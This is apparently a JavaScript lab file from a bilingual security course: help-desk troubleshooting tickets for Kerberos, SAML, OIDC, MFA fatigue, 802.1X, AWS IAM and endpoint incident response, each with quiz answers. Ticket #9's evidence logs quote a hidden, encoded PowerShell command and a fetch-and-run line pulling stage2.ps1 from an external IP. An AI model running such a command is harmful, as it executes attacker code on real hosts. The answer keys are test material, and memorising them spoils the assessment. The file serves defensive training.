// labs/lab-17-iam-troubleshooting/lab.js — IAM help desk: tickets de Kerberos, SAML, OIDC, MFA, 802.1X, IAM cloud y endpoint (3.1, 3.2)
LabEngine.init({
  id: "lab-17",
  title: "Lab 17 — IAM help desk",
  subtitle_es: "Resolver tickets reales de identidad (Kerberos, SAML, OIDC, MFA, 802.1X, IAM cloud) y cerrar con la respuesta en el endpoint",
  objectives: ["3.1", "3.2"],
  minutes: 60,
  scenario:
    "<p>You are the identity and endpoint security engineer at <strong>Northwind Retail</strong> (2,400 employees). The company uses Active Directory with Kerberos for internal applications, a corporate IdP federated through SAML and OpenID Connect with several SaaS applications, 802.1X with EAP-TLS on the wired and wireless networks, and workloads in AWS.</p>" +
    "<p>Monday morning, the help desk queue is full. Each ticket below contains the artifact the first-line analyst attached. For every ticket you must find <strong>where the flow breaks</strong>, which comparison does not match, and the <strong>least risky fix</strong>. Do not weaken a security control to make an error disappear.</p>",
  scenario_es:
    "<p>Eres ingeniero de identidad y seguridad de endpoints en Northwind Retail (AD con Kerberos, IdP federado por SAML y OIDC, 802.1X con EAP-TLS y cargas en AWS). La cola del help desk está llena: cada ticket trae un artefacto. Debes localizar dónde se rompe el flujo, qué comparación no coincide y cuál es la corrección menos arriesgada, sin rebajar ningún control.</p>",
  skills: [
    "Leer errores y eventos de Kerberos (4768/4769/4771) y localizar desfase de reloj y SPN duplicados",
    "Depurar assertions SAML (NotOnOrAfter, Audience) y errores OIDC (redirect_uri, JWKS, claims)",
    "Reconocer una ráfaga de MFA fatigue en logs del IdP",
    "Diagnosticar un fallo EAP-TLS en un log de RADIUS",
    "Corregir una trust policy de AWS mal escrita",
    "Mapear evidencias de endpoint a TTPs de ATT&CK y elegir controles preventivos",
    "Ordenar una respuesta a incidente en un equipo comprometido"
  ],
  steps: [
    {
      title: "Ticket #1 — Kerberos: users cannot open the HR portal",
      body:
        "<p>Since 08:00, users get a login prompt that keeps failing on <code>hr.northwind.local</code>. The portal runs on <code>HR-APP01</code>, a virtual machine that was restored from a snapshot over the weekend. The first-line analyst pasted the domain controller event.</p>",
      body_es: "<p>El portal de RR. HH. corre en una VM restaurada de un snapshot y los usuarios no pueden entrar. El analista pegó el evento del DC.</p>",
      artifact: {
        title: "DC01 — Security log (Event ID 4769)",
        lang: "text",
        content:
          "Log Name:      Security\nSource:        Microsoft-Windows-Security-Auditing\nEvent ID:      4769\nTask Category: Kerberos Service Ticket Operations\nKeywords:      Audit Failure\n\n" +
          "A Kerberos service ticket was requested.\n  Account Name:     HR-APP01$@NORTHWIND.LOCAL\n  Service Name:     krbtgt/NORTHWIND.LOCAL\n  Client Address:   ::ffff:10.20.30.41\n  Failure Code:     0x25\n"
      },
      task: {
        type: "single",
        stem: "What does Failure Code 0x25 MOST likely indicate?",
        stem_es: "¿Qué indica MÁS probablemente el Failure Code 0x25?",
        choices: [
          "The service principal name is registered on two accounts",
          "The client's clock differs from the KDC clock by more than the allowed tolerance",
          "The user's password has expired",
          "The service ticket was encrypted with an unsupported algorithm"
        ],
        answer: 1,
        rationale: [
          "Un SPN duplicado genera KDC_ERR_PRINCIPAL_NOT_UNIQUE (10) o una caída a NTLM.",
          "0x25 = 37 = KRB_AP_ERR_SKEW: la diferencia de hora supera la tolerancia (5 minutos por defecto). Cuadra con una VM restaurada de un snapshot.",
          "Una contraseña caducada produce 4771 / KDC_ERR_PREAUTH_FAILED (0x18) o 0x17, no 0x25.",
          "Un problema de cifrado sería KDC_ERR_ETYPE_NOTSUPP (0xE), no 0x25."
        ],
        hint: "Convierte 0x25 a decimal y recuerda la tabla de errores de Kerberos del diagrama.",
        explanation: "0x25 es 37 en decimal: KRB_AP_ERR_SKEW, desfase de reloj. Restaurar una VM la deja con la hora del momento del snapshot."
      },
      debrief:
        "<p>Kerberos usa un <em>authenticator</em> con timestamp para evitar replays; por eso exige relojes coherentes (tolerancia de 5 minutos por defecto). La corrección es <strong>sincronizar la hora</strong> con la jerarquía del dominio (el PDC emulator es la raíz) y revisar la integración de hora del hipervisor. Ampliar la tolerancia abriría una ventana de replay mayor.</p>"
    },
    {
      title: "Ticket #1 (cont.) — Measure the skew",
      body: "<p>Before closing the ticket you compare the clocks reported by both systems.</p>",
      body_es: "<p>Compara los relojes de ambos sistemas.</p>",
      artifact: {
        title: "w32tm /stripchart (excerpt) and VM console",
        lang: "text",
        content:
          "DC01  : 2026-11-30 09:15:00 (UTC)\nHR-APP01: 2026-11-30 09:23:00 (UTC)\n\nKerberos policy: Maximum tolerance for computer clock synchronization = 5 minutes"
      },
      task: {
        type: "input",
        stem: "By how many seconds does the skew exceed the allowed tolerance?",
        stem_es: "¿Cuántos segundos supera el desfase a la tolerancia permitida?",
        accept: ["180"],
        normalize: "number",
        placeholder: "Segundos",
        hint: "Desfase total en segundos menos 5 × 60.",
        explanation: "El desfase es de 8 minutos (480 s). La tolerancia es de 300 s, así que la supera en 180 s."
      },
      debrief:
        "<p>Cualquier valor por encima de 300 s provoca el error. La solución es <code>w32tm /resync</code> en el servidor (y revisar que sincroniza con el dominio y no con el reloj del host del hipervisor), no cambiar la política de tolerancia.</p>"
    },
    {
      title: "Ticket #2 — Kerberos: the finance site falls back to NTLM",
      body:
        "<p>The new finance intranet site works but all users are prompted for credentials and the proxy shows NTLM authentication. The web farm is reached through the alias <code>fin.northwind.local</code>. An administrator runs a duplicate-SPN check.</p>",
      body_es: "<p>El sitio funciona pero cae a NTLM. Se ejecuta la comprobación de SPN duplicados.</p>",
      artifact: {
        title: "setspn -X",
        lang: "text",
        content:
          "Checking domain DC=northwind,DC=local\n\nHTTP/fin.northwind.local is registered on these accounts:\n    CN=svc-fin-old,OU=Service Accounts,DC=northwind,DC=local\n    CN=svc-fin-web,OU=Service Accounts,DC=northwind,DC=local\n\nfound 1 group of duplicate SPNs."
      },
      task: {
        type: "single",
        stem: "Which action BEST fixes the issue?",
        stem_es: "¿Qué acción lo resuelve MEJOR?",
        choices: [
          "Disable Kerberos for the site and keep NTLM as the permanent protocol",
          "Remove the SPN from the obsolete svc-fin-old account so that it exists only on svc-fin-web",
          "Register the same SPN on a third account as a backup",
          "Enable unconstrained delegation for svc-fin-web"
        ],
        answer: 1,
        rationale: [
          "Quita las ventajas de Kerberos (autenticación mutua, sin relay) y deja un protocolo más débil.",
          "El KDC necesita exactamente una cuenta por SPN para elegir la clave del ticket. Se elimina el duplicado en la cuenta antigua (setspn -D).",
          "Triplicar el SPN agrava el problema.",
          "La delegación no corrige la ambigüedad del SPN y unconstrained es una mala práctica."
        ],
        hint: "¿Cuántas cuentas puede registrar el mismo SPN?",
        explanation: "Un SPN debe pertenecer a una sola cuenta. Elimina el duplicado en la cuenta obsoleta con setspn -D."
      },
      debrief:
        "<p>Cuando un SPN está duplicado el KDC no puede decidir con qué clave cifrar el ticket y el cliente cae a NTLM. Aprovecha para pasar la cuenta del sitio a una <strong>gMSA</strong> y desactivar RC4 de forma gradual.</p>"
    },
    {
      title: "Ticket #3 — SAML: the expense SaaS rejects the login",
      body:
        "<p>Users get 'Login failed' on the SaaS expense application, which is federated with the corporate IdP. The vendor support sends the decoded assertion and its own validation log.</p>",
      body_es: "<p>La app SaaS rechaza el login. El proveedor envía la assertion decodificada y su log.</p>",
      artifact: [
        {
          title: "Decoded SAML assertion (excerpt)",
          lang: "xml",
          content:
            "<saml:Assertion IssueInstant=\"2026-11-30T09:14:02Z\">\n" +
            "  <saml:Issuer>https://idp.northwind.example/metadata</saml:Issuer>\n" +
            "  <saml:Conditions NotBefore=\"2026-11-30T09:13:32Z\" NotOnOrAfter=\"2026-11-30T09:19:32Z\">\n" +
            "    <saml:AudienceRestriction>\n" +
            "      <saml:Audience>https://expenses.vendor.com/saml</saml:Audience>\n" +
            "    </saml:AudienceRestriction>\n" +
            "  </saml:Conditions>\n" +
            "</saml:Assertion>"
        },
        {
          title: "Vendor SP validation log",
          lang: "text",
          content:
            "09:21:40Z sp-eu-2 INFO  received SAMLResponse from issuer https://idp.northwind.example/metadata\n" +
            "09:21:40Z sp-eu-2 INFO  signature OK (cert fingerprint 3A:9F:...:C1)\n" +
            "09:21:40Z sp-eu-2 WARN  assertion expired: now=09:21:40Z NotOnOrAfter=09:19:32Z\n" +
            "09:21:40Z sp-eu-2 WARN  audience mismatch: expected https://expenses.vendor.com/saml/metadata got https://expenses.vendor.com/saml"
        }
      ],
      task: {
        type: "multi",
        stem: "Which TWO problems explain the rejected login?",
        stem_es: "¿Qué DOS problemas explican el rechazo?",
        choices: [
          "The IdP signing certificate was rotated and the SP has the old one",
          "The assertion arrived after NotOnOrAfter, so the clocks of the IdP and the SP differ",
          "The Audience in the assertion does not match the entity ID that the SP expects",
          "The ACS URL is registered with http instead of https",
          "The NameID format is persistent instead of email address"
        ],
        answer: [1, 2],
        rationale: [
          "El log dice 'signature OK': la firma se verifica, así que el certificado no es el problema.",
          "La assertion se emitió a las 09:14 con validez hasta las 09:19:32 y el SP la evalúa a las 09:21:40: o los relojes difieren o el flujo tardó demasiado; hay que sincronizar con NTP y comprobar el retraso.",
          "El SP espera .../saml/metadata y el IdP envía .../saml: hay que alinear el entityID/Audience configurado en el IdP.",
          "No hay ningún mensaje sobre destino o ACS en el log.",
          "El formato de NameID no aparece en los errores; no es la causa."
        ],
        hint: "Mira solo los mensajes WARN: ¿qué dos comparaciones falla el SP?",
        explanation: "Los dos WARN indican: expiración (NotOnOrAfter vs. hora actual) y audience mismatch. La firma es correcta."
      },
      debrief:
        "<p>Dos fallos independientes en la misma petición: <strong>tiempo</strong> y <strong>audiencia</strong>. Corrige NTP en IdP y SP (la assertion es válida solo unos minutos) y alinea el entityID. Nunca desactives la validación de firma ni alargues la validez a horas.</p>"
    },
    {
      title: "Ticket #4 — OIDC: 'redirect_uri mismatch' after the portal migration",
      body:
        "<p>The customer portal moved behind a new reverse proxy. Since then, the IdP shows an error page before asking for credentials. The app registration and the authorization request are attached.</p>",
      body_es: "<p>El portal se movió tras un proxy inverso nuevo y el IdP muestra un error antes de pedir credenciales.</p>",
      artifact: [
        {
          title: "App registration (IdP)",
          lang: "json",
          content:
            "{\n  \"client_id\": \"portal-web\",\n  \"redirect_uris\": [\n    \"https://portal.northwind.example/signin-oidc\"\n  ],\n  \"grant_types\": [\"authorization_code\"],\n  \"pkce_required\": true\n}"
        },
        {
          title: "Authorization request captured in the browser",
          lang: "text",
          content:
            "GET /authorize?response_type=code\n  &client_id=portal-web\n  &redirect_uri=https%3A%2F%2Fportal.northwind.example%2Fsignin-oidc%2F\n  &scope=openid%20profile%20email\n  &code_challenge=E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM\n  &code_challenge_method=S256\n  &state=af0ifjsldkj\n\nIdP response: error=invalid_request  error_description=redirect_uri mismatch"
        }
      ],
      task: {
        type: "single",
        stem: "Which change BEST resolves the error without weakening the IdP?",
        stem_es: "¿Qué cambio resuelve el error MEJOR sin debilitar el IdP?",
        choices: [
          "Register https://*.northwind.example/* as a wildcard redirect URI",
          "Disable the redirect URI check for the portal-web client",
          "Make the application send exactly the registered redirect_uri (or register the exact new URI)",
          "Remove PKCE from the client so the request is accepted"
        ],
        answer: 2,
        rationale: [
          "Los wildcards en redirect URI facilitan el robo del code mediante open redirects.",
          "La comparación exacta es la defensa contra la redirección del code a un atacante; desactivarla elimina el control.",
          "La petición lleva una barra final (/signin-oidc/) que no está registrada. La comparación es exacta: se alinea la app (o se registra esa URI exacta).",
          "PKCE no tiene relación con el redirect_uri y protege contra la interceptación del code."
        ],
        hint: "Compara carácter por carácter las dos URI.",
        explanation: "La URI registrada es https://portal.northwind.example/signin-oidc y la enviada termina en una barra. Se debe alinear."
      },
      debrief:
        "<p>El IdP compara el <code>redirect_uri</code> <strong>exactamente</strong> (esquema, host, puerto, ruta y barra final). Tras mover una app detrás de un proxy, el esquema (http/https) o el host que la app construye suelen cambiar: configura las cabeceras <code>X-Forwarded-*</code> o la URL pública de la app.</p>"
    },
    {
      title: "Ticket #5 — API gateway: classify the token errors",
      body:
        "<p>The payroll API returns 401 or 403 to different clients. The gateway log below shows the validation failure for each. Match each log line to the fix.</p>",
      body_es: "<p>Empareja cada línea de log del gateway con su corrección.</p>",
      artifact: {
        title: "api-gw — token validation log",
        lang: "text",
        content:
          "10:02:11 401 client=mobile  jwt: kid 'key-2026-11b' not found in cached JWKS\n" +
          "10:02:14 401 client=batch   jwt: aud claim 'api://payroll-test' != expected 'api://payroll'\n" +
          "10:02:19 401 client=intranet jwt: token expired at 10:01:58 (now 10:02:19, skew 0s)\n" +
          "10:02:25 403 client=hr-app  token valid; required scope 'payroll.read' missing (granted: openid profile)\n" +
          "10:02:30 401 client=partner jwt: iss 'https://login.partner-tenant.example' not in allowed issuers"
      },
      task: {
        type: "match",
        stem: "Match each failing client to the BEST fix.",
        stem_es: "Empareja cada cliente con la MEJOR corrección.",
        pairs: [
          ["mobile (unknown kid)", "Refresh the JWKS from the issuer's jwks_uri when an unknown kid appears"],
          ["batch (wrong audience)", "Request tokens for the production API audience in the client configuration"],
          ["intranet (expired token)", "Use the refresh token flow or request a new access token before expiry"],
          ["hr-app (valid token, 403)", "Request and consent to the payroll.read scope"],
          ["partner (unexpected issuer)", "Review whether to add the partner tenant to the allowed issuers through a controlled change"]
        ],
        extra: ["Disable signature validation on the gateway"],
        hint: "401 es 'no autenticado / token inválido'; 403 es 'autenticado pero sin permiso'.",
        explanation: "kid desconocido = JWKS rotado; aud incorrecto = token de otro entorno; exp = renovar; 403 = falta el scope; iss distinto = emisor no permitido (decisión de gobierno, no de configuración rápida)."
      },
      debrief:
        "<p>Cada comparación del JWT cierra una puerta: <code>aud</code> impide usar un token en otra API, <code>iss</code> evita aceptar emisores no autorizados y <code>exp</code> limita la vida de un token robado. Un 403 con token válido es <strong>autorización</strong> (scope), no autenticación.</p>"
    },
    {
      title: "Ticket #6 — Security alert: a suspicious MFA pattern",
      body:
        "<p>The SIEM raised a medium alert for the user <code>lmorales</code> in Finance. She says she was asleep and does not remember approving anything. This is the IdP sign-in log.</p>",
      body_es: "<p>El SIEM avisa por un patrón de MFA en la cuenta de una usuaria de Finanzas que dormía.</p>",
      artifact: {
        title: "IdP sign-in log (user = lmorales)",
        lang: "text",
        content:
          "02:10:55 primary_auth=SUCCESS ip=203.0.113.9 country=XX device=unregistered\n" +
          "02:11:03 mfa=push result=DENIED\n" +
          "02:11:41 mfa=push result=TIMEOUT\n" +
          "02:12:17 mfa=push result=TIMEOUT\n" +
          "02:12:40 mfa=push result=DENIED\n" +
          "02:13:02 mfa=push result=TIMEOUT\n" +
          "02:13:44 mfa=push result=APPROVED\n" +
          "02:13:47 session=ESTABLISHED app=finance-erp token_issued=yes"
      },
      task: {
        type: "input",
        stem: "How many MFA push requests were denied or unanswered before the approval?",
        stem_es: "¿Cuántas solicitudes push se denegaron o quedaron sin respuesta antes de la aprobación?",
        accept: ["5"],
        normalize: "number",
        placeholder: "Número de solicitudes",
        hint: "Cuenta DENIED y TIMEOUT, sin contar la APPROVED.",
        explanation: "Dos DENIED y tres TIMEOUT: cinco solicitudes fallidas antes de la aprobación (la contraseña ya la tenía el atacante)."
      },
      debrief:
        "<p>Es <strong>MFA fatigue</strong> (ATT&CK T1621): contraseña válida desde una IP y un dispositivo desconocidos y una ráfaga de pushes hasta que alguien aprueba. Respuesta: <strong>revocar sesiones y tokens</strong>, resetear la contraseña, revisar lo que hizo la sesión en finance-erp y activar <strong>number matching</strong>, límites de intentos y MFA resistente al phishing (FIDO2). El 'approve' final es una señal de compromiso, no un fallo de la usuaria.</p>"
    },
    {
      title: "Ticket #7 — 802.1X: laptops fail to join the corporate Wi-Fi",
      body:
        "<p>Twelve laptops from the Santiago office cannot join the corporate SSID that uses EAP-TLS. The first-line analyst attached the RADIUS debug output for one of them.</p>",
      body_es: "<p>Doce portátiles no se conectan a la Wi-Fi con EAP-TLS. Se adjunta el log del RADIUS.</p>",
      artifact: {
        title: "FreeRADIUS debug — radius01",
        lang: "text",
        content:
          "(41) Received Access-Request Id 118 from 10.20.0.9:51823 to 10.20.0.5:1812 length 241\n" +
          "(41)   User-Name = \"host/SCL-LT-0412.northwind.local\"\n" +
          "(41)   NAS-Identifier = \"ap-scl-03\"\n" +
          "(41) eap: Peer sent EAP Response (code 2) ID 7 length 35, EAP-Type = TLS\n" +
          "(41) eap_tls: Peer certificate chain verification: CN=SCL-LT-0412.northwind.local, notAfter=Nov 29 23:59:59 2026 GMT\n" +
          "(41) eap_tls: ERROR: TLS Alert read:fatal:certificate expired\n" +
          "(41) eap: Failed continuing EAP TLS (13) session. EAP sub-module failed\n" +
          "(41) Sent Access-Reject Id 118 from 10.20.0.5:1812 to 10.20.0.9:51823"
      },
      task: {
        type: "single",
        stem: "What is the root cause, and what is the BEST long-term fix?",
        stem_es: "¿Cuál es la causa raíz y la MEJOR solución a largo plazo?",
        choices: [
          "The RADIUS shared secret differs between ap-scl-03 and radius01; reconfigure the access point",
          "The laptops do not trust the RADIUS server CA; push the root certificate by GPO",
          "The laptops' client certificates expired; fix certificate auto-enrollment and add expiry monitoring",
          "The users' passwords expired; force a password reset for the Santiago office"
        ],
        answer: 2,
        rationale: [
          "El RADIUS sí recibió y procesó la petición: si el secreto fuera incorrecto, descartaría el paquete sin más detalle.",
          "El fallo viene de la comprobación del certificado del cliente (notAfter anterior a la fecha), no de la confianza del cliente en el servidor.",
          "El certificado de cliente caducó (notAfter = 29 nov). A largo plazo se corrige la renovación automática (GPO/MDM) y se monitoriza la caducidad con aviso previo.",
          "EAP-TLS no usa contraseña: la identidad es el certificado del equipo."
        ],
        hint: "Lee el campo notAfter y el TLS Alert.",
        explanation: "TLS Alert 'certificate expired' sobre el certificado del peer (cliente) en EAP-TLS: el certificado de cliente de los equipos ha caducado."
      },
      debrief:
        "<p>Con <strong>EAP-TLS</strong> el ciclo de vida de los certificados <em>es</em> el ciclo de vida del acceso a la red. Renueva los afectados (auto-enrollment por GPO o MDM) y crea un informe de caducidades a 30/14/7 días. Un truco de diagnóstico: si el RADIUS <strong>no registra nada</strong>, el problema está antes (puerto, supplicant o shared secret); si registra un TLS alert, lee qué lado rechazó a quién.</p>"
    },
    {
      title: "Ticket #8 — AWS: the CI pipeline cannot assume the deploy role",
      body:
        "<p>The deployment pipeline (user <code>ci-bot</code> in account 111111111111) must assume the role <code>deploy-role</code> in the production account 222222222222. It fails with AccessDenied. The cloud team attached the trust policy and the error.</p>",
      body_es: "<p>El pipeline no puede asumir el rol de despliegue en la cuenta de producción. Se adjuntan la trust policy y el error.</p>",
      artifact: [
        {
          title: "Trust policy of arn:aws:iam::222222222222:role/deploy-role",
          lang: "json",
          content:
            "{\n  \"Version\": \"2012-10-17\",\n  \"Statement\": [\n    {\n      \"Effect\": \"Allow\",\n      \"Principal\": { \"AWS\": \"arn:aws:iam::999999999999:root\" },\n      \"Action\": \"sts:GetSessionToken\"\n    }\n  ]\n}"
        },
        {
          title: "CLI error from the pipeline",
          lang: "text",
          content:
            "An error occurred (AccessDenied) when calling the AssumeRole operation: User: arn:aws:iam::111111111111:user/ci-bot is not authorized to perform: sts:AssumeRole on resource: arn:aws:iam::222222222222:role/deploy-role"
        }
      ],
      task: {
        type: "multi",
        stem: "Which TWO changes fix the trust policy?",
        stem_es: "¿Qué DOS cambios corrigen la trust policy?",
        choices: [
          "Change the Action to sts:AssumeRole",
          "Change the Principal account to 111111111111 (the account of ci-bot)",
          "Set the Principal to \"*\" so that any caller can assume the role",
          "Attach AdministratorAccess to the deploy-role",
          "Change the Effect to Deny"
        ],
        answer: [0, 1],
        rationale: [
          "Una trust policy debe autorizar sts:AssumeRole (o la variante de federación); GetSessionToken no sirve para asumir un rol.",
          "El Principal apunta a una cuenta equivocada (9999...); debe ser la cuenta del llamador (o, mejor, el ARN concreto de ci-bot o su rol).",
          "Principal * permite que cualquiera asuma el rol: viola el mínimo privilegio.",
          "Los permisos del rol no son el problema; esto lo agravaría y rompe el mínimo privilegio.",
          "Un Deny impediría aún más el acceso."
        ],
        hint: "Una trust policy responde a 'quién puede asumir el rol': Principal y Action.",
        explanation: "Faltan el principal correcto y la acción sts:AssumeRole. Mejor aún: restringir al ARN de ci-bot y añadir una condición (MFA o ExternalId si es un tercero)."
      },
      debrief:
        "<p>Separa dos preguntas: la <strong>trust policy</strong> (quién puede asumir el rol) y la <strong>permissions policy</strong> (qué puede hacer después). Además, <code>ci-bot</code> necesita permiso <code>sts:AssumeRole</code> en su propia cuenta. Un <em>explicit deny</em> en cualquier SCP o boundary vencería a todo lo anterior: prueba con el IAM policy simulator y revisa CloudTrail.</p>"
    },
    {
      title: "Ticket #9 — Endpoint alert: Word launches PowerShell",
      body:
        "<p>The EDR flagged a finance laptop. The analyst exported the process creation event (Sysmon ID 1) and the PowerShell script block log (ID 4104).</p>",
      body_es: "<p>El EDR marcó un portátil de finanzas. Se adjuntan el evento Sysmon 1 y el 4104 de PowerShell.</p>",
      artifact: [
        {
          title: "Sysmon Event ID 1 — process created",
          lang: "text",
          content:
            "UtcTime: 2026-11-30 10:42:07.311\nImage: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\nCommandLine: powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4A...(truncated)\nParentImage: C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE\nUser: NORTHWIND\\ana    IntegrityLevel: Medium\nHashes: SHA256=9F2C...E1"
        },
        {
          title: "PowerShell 4104 — Script Block Logging (decoded)",
          lang: "text",
          content:
            "Creating Scriptblock text (1 of 1):\nIEX (New-Object Net.WebClient).DownloadString('http://203.0.113.50/stage2.ps1')\nScriptBlock ID: 6d1c0b3e-..."
        }
      ],
      task: {
        type: "single",
        stem: "Which statement correctly classifies the activity and gives the FIRST response action?",
        stem_es: "¿Qué afirmación clasifica correctamente la actividad e indica la PRIMERA acción de respuesta?",
        choices: [
          "Unauthorized execution (for example T1059); isolate the host from the network with the EDR and preserve evidence",
          "Benign administrative scripting; add an exclusion for WINWORD.EXE to reduce alert noise",
          "Credential dumping (T1003); reset the password of the domain administrator accounts only",
          "Defensive evasion only; delete the downloaded script and close the alert"
        ],
        answer: 0,
        rationale: [
          "Un documento de Office que lanza PowerShell oculto, codificado y que descarga y ejecuta código remoto es ejecución no autorizada (T1059, normalmente vía T1204 con documento adjunto). Se contiene primero y se preserva la evidencia.",
          "Añadir una exclusión es justo lo que busca un atacante y no hay nada que sugiera administración legítima.",
          "No hay evidencia de acceso a LSASS ni volcado de credenciales en estos eventos; además la respuesta ignora el equipo comprometido.",
          "Hay evasión parcial (ocultar la ventana, codificar), pero borrar el script destruye evidencia y no es contención."
        ],
        hint: "Mira el proceso padre y qué descarga el 4104.",
        explanation: "Padre Office + PowerShell oculto/codificado + descarga remota = unauthorized execution. Contener, preservar evidencia, investigar el alcance."
      },
      debrief:
        "<p>El 4104 sirve precisamente para esto: el log del proceso solo mostraba Base64; <strong>Script Block Logging</strong> revela el código real. Controles preventivos que habrían ayudado: reglas <strong>ASR</strong> (bloquear que Office cree procesos hijo), <strong>application control</strong> y filtrado de correo. La IP externa del 4104 es un IOC para buscar en el resto de la flota.</p>"
    },
    {
      title: "Ticket #10 — Map the endpoint evidence to the TTPs",
      body:
        "<p>While scoping the incident, the SOC collected five findings from the SIEM. Map each one to the TTP and its MITRE ATT&amp;CK technique.</p>",
      body_es: "<p>Mapea cada hallazgo del SIEM con su TTP y técnica de ATT&amp;CK.</p>",
      artifact: {
        title: "SIEM findings (last 2 hours)",
        lang: "text",
        content:
          "F1  Sysmon 10: C:\\Users\\Public\\svc.exe opened lsass.exe (GrantedAccess 0x1010) on SCL-LT-0412\n" +
          "F2  Event 4624 type 3 from SCL-LT-0412 to 38 different servers within 9 minutes (user: local admin)\n" +
          "F3  Event 1102: the Security log was cleared on FILE-02 at 03:14\n" +
          "F4  Event 4728: the account 'tmp-support' was added to a privileged group at 03:20\n" +
          "F5  WINWORD.EXE spawned powershell.exe with an encoded command on SCL-LT-0412"
      },
      task: {
        type: "match",
        stem: "Match each finding to the technique it MOST likely represents.",
        stem_es: "Empareja cada hallazgo con la técnica que MÁS probablemente representa.",
        pairs: [
          ["F1 — a process opens LSASS memory", "OS Credential Dumping (T1003)"],
          ["F2 — network logons from one host to many servers", "Remote Services / lateral movement (T1021)"],
          ["F3 — Security log cleared", "Indicator Removal on Host (T1070)"],
          ["F4 — a new account added to a privileged group", "Privilege escalation / account manipulation"],
          ["F5 — Office spawns an encoded PowerShell", "Command and Scripting Interpreter (T1059)"]
        ],
        extra: ["Exploit Public-Facing Application (T1190)"],
        hint: "Piensa qué recurso toca cada evidencia: memoria, red, logs, grupos, intérprete.",
        explanation: "F1 → credential dumping; F2 → movimiento lateral; F3 → defensive evasion (T1070); F4 → escalada de privilegios/manipulación de cuentas; F5 → ejecución mediante intérprete (T1059)."
      },
      debrief:
        "<p>La cadena completa cuenta la historia: ejecución (F5) → robo de credenciales (F1) → movimiento lateral con ellas (F2) → privilegios (F4) → borrado de rastros (F3). Un solo control rara vez la corta: la defensa en capas permite cortarla en <em>cualquiera</em> de los eslabones.</p>"
    },
    {
      title: "Ticket #11 — Respond to the compromised laptop",
      body:
        "<p>The incident commander asks you to order the response actions for SCL-LT-0412 and the accounts that were used from it.</p>",
      body_es: "<p>El responsable de incidentes pide ordenar las acciones de respuesta.</p>",
      task: {
        type: "order",
        stem: "Place the response actions in the correct order.",
        stem_es: "Ordena las acciones de respuesta.",
        items: [
          "Isolate the laptop from the network with the EDR containment feature",
          "Capture volatile evidence and export the EDR and Sysmon telemetry",
          "Scope the incident: search the SIEM for the same indicators and for logons made with the exposed accounts",
          "Reset the exposed passwords, revoke sessions and tokens, and rotate the LAPS password of the affected hosts",
          "Reimage the laptop and restore it to the compliant baseline",
          "Document lessons learned and tune detections and preventive controls"
        ],
        hint: "Contener → preservar → acotar → erradicar credenciales → recuperar → aprender.",
        explanation: "Contención primero, después evidencia, alcance, credenciales (para que el atacante no regrese), recuperación y lecciones aprendidas."
      },
      debrief:
        "<p>Reiniciar o reinstalar antes de preservar evidencia destruye la memoria volátil. Rotar credenciales <em>antes</em> de saber qué cuentas se expusieron deja huecos; por eso el alcance va antes. El paso final cierra el ciclo: cada incidente debe traducirse en un control nuevo o afinado.</p>"
    },
    {
      title: "Ticket #12 — Prevent recurrence",
      body:
        "<p>The post-incident review found: Office could start PowerShell, the laptop user was a local administrator, the local administrator password was identical on all laptops, and LSASS could be opened by any process running as administrator.</p>",
      body_es: "<p>La revisión posincidente halló cuatro debilidades en el endpoint. Elige las mejoras de mayor impacto.</p>",
      task: {
        type: "multi",
        stem: "Which of the following controls address the weaknesses found in the review?",
        stem_es: "¿Qué controles abordan las debilidades halladas en la revisión?",
        choices: [
          "Application control in enforce mode plus ASR rules that block Office child processes",
          "Remove local administrator rights for users and deploy Windows LAPS",
          "A second antivirus engine with daily signature updates",
          "Enable Credential Guard and LSA protection on all laptops",
          "A longer retention period for the Security log on the laptop"
        ],
        answer: [0, 1, 3],
        rationale: [
          "Corta el eslabón de ejecución no autorizada: Office no puede lanzar PowerShell y los binarios desconocidos no se ejecutan.",
          "Quitar el admin local frena la escalada y LAPS hace única la contraseña local, de modo que un portátil comprometido no abre los demás.",
          "Más firmas no cubren técnicas de comportamiento ni el uso de herramientas legítimas del sistema.",
          "Aísla los secretos y protege LSASS: el volcado de credenciales deja de ser útil aunque haya privilegios de administrador.",
          "Retener más tiempo el log en el propio portátil no previene nada y el atacante puede borrarlo; lo correcto es reenviarlo al SIEM."
        ],
        hint: "Una debilidad, un control: ejecución, privilegios/contraseña local y memoria de LSASS.",
        explanation: "Cada debilidad tiene un control directo: ejecución (allow-list + ASR), privilegios y contraseña local (EPM + LAPS) y LSASS (Credential Guard + LSA protection)."
      },
      debrief:
        "<p>Los tres controles actúan sobre eslabones distintos de la cadena y se complementan; se acompañan con reenvío de logs al SIEM. En el examen, justifica siempre cada control por el <strong>eslabón concreto</strong> que corta y descarta los que no atacan ninguna debilidad del escenario.</p>"
    }
  ],
  takeaways: [
    "Antes de tocar la configuración, ubica el fallo en el flujo y busca la comparación que no coincide (hora, nombre, URL, clave, audiencia).",
    "Kerberos: 0x25 = desfase de reloj; SPN ausente/duplicado = principal unknown o caída a NTLM; la solución no es ampliar la tolerancia ni desactivar Kerberos.",
    "SAML y OIDC comparan exactamente: Audience, ACS URL, redirect_uri, iss, aud. Una rotación de claves exige actualizar metadata o JWKS.",
    "MFA fatigue se reconoce por la ráfaga de pushes y se corrige con number matching y MFA resistente al phishing, además de revocar sesiones.",
    "En EAP-TLS, el ciclo de vida del certificado es el ciclo de vida del acceso: automatiza la renovación y monitoriza la caducidad.",
    "Cloud IAM: un explicit deny gana siempre; la trust policy dice quién asume el rol y la permissions policy qué puede hacer.",
    "En el endpoint, cada TTP depende de un recurso que un control puede quitar: allow-list, Credential Guard, LAPS, host firewall y logs fuera del equipo.",
    "Respuesta a incidente: contener, preservar, acotar, rotar credenciales, recuperar y aprender."
  ],
  theory: [
    { label: "Semana 07 — Kerberos desde el punto de vista del administrador", href: "../../semana-07-eng-iam/teoria.html#kerberos" },
    { label: "Semana 07 — Troubleshooting de SAML", href: "../../semana-07-eng-iam/teoria.html#saml-ts" },
    { label: "Semana 07 — Troubleshooting de OAuth y OIDC", href: "../../semana-07-eng-iam/teoria.html#oidc-ts" },
    { label: "Semana 07 — MFA, bucles de SSO y SAE", href: "../../semana-07-eng-iam/teoria.html#mfa" },
    { label: "Semana 07 — IEEE 802.1X y EAP", href: "../../semana-07-eng-iam/teoria.html#dot1x" },
    { label: "Semana 07 — Cloud IAM: políticas de acceso y de confianza", href: "../../semana-07-eng-iam/teoria.html#cloud-iam" },
